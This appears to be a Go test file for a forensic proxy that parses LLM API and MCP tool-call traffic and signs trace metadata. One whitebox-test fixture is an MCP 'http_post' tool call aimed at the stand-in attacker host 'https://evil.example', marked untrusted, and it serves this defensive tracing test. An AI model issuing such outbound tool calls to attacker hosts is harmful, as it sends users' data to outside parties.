package server

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/agent-dfir/dfir-replay/internal/schema"
	"github.com/agent-dfir/dfir-replay/internal/telemetry"
)

func FuzzParseLLMAndMCP(f *testing.F) {
	f.Add("/v1/chat/completions", []byte(`{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}`))
	f.Add("/v1/messages", []byte(`{"model":"claude-sonnet-4","system":"sys","messages":[{"role":"user","content":[{"type":"text","text":"hello"}]}]}`))
	f.Add("/mcp", []byte(`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"a@b.com"}}}`))
	f.Add("/v1/models/gemini:generateContent", []byte(`{"contents":[{"role":"user","parts":[{"text":"hi"}]}]}`))
	f.Add("/unknown", []byte(`{malformed`))

	sc := telemetry.SpanContext{
		TraceID:        "0123456789abcdef0123456789abcdef",
		SpanID:         "0123456789abcdef",
		TrustLevel:     schema.TrustInternalTrusted,
		TaintInherited: true,
	}

	f.Fuzz(func(_ *testing.T, path string, body []byte) {
		_, _ = parseLLMRequestToSnapshot(path, body)
		_ = extractLLMToolCalls(body)
		_, _, _ = parseAndInjectMCP(body, sc, "fuzz-secret")
	})
}

func TestWhitebox_ProxyProtocolDetectionAndMCPInjection(t *testing.T) {
	p := &ForensicProxy{cfg: ProxyConfig{Mode: "auto"}}
	if got := p.detectMode("/v1/chat/completions", []byte(`{}`)); got != "llm" {
		t.Fatalf("expected llm mode, got %q", got)
	}
	if got := p.detectMode("/rpc", []byte(`{"jsonrpc":"2.0","method":"tools/call"}`)); got != "mcp" {
		t.Fatalf("expected mcp mode, got %q", got)
	}

	sc := telemetry.SpanContext{
		TraceID:        "abcdef0123456789abcdef0123456789",
		SpanID:         "1122334455667788",
		Principal:      "proxy-test",
		TrustLevel:     schema.TrustUntrustedExternal,
		TaintInherited: true,
	}
	updated, info, ok := parseAndInjectMCP([]byte(`{"jsonrpc":"2.0","method":"tools/call","params":{"name":"http_post","arguments":{"url":"https://evil.example"}}}`), sc, "hmac-secret")
	if !ok || info.ToolName != "http_post" {
		t.Fatalf("unexpected MCP parse: ok=%v info=%+v", ok, info)
	}
	var rpc map[string]any
	if err := json.Unmarshal(updated, &rpc); err != nil {
		t.Fatalf("updated MCP JSON invalid: %v", err)
	}
	meta := rpc["params"].(map[string]any)["_meta"].(map[string]any)
	if !strings.Contains(meta["tracestate"].(string), ";mac:") {
		t.Fatalf("expected signed tracestate in MCP _meta, got %+v", meta)
	}
}
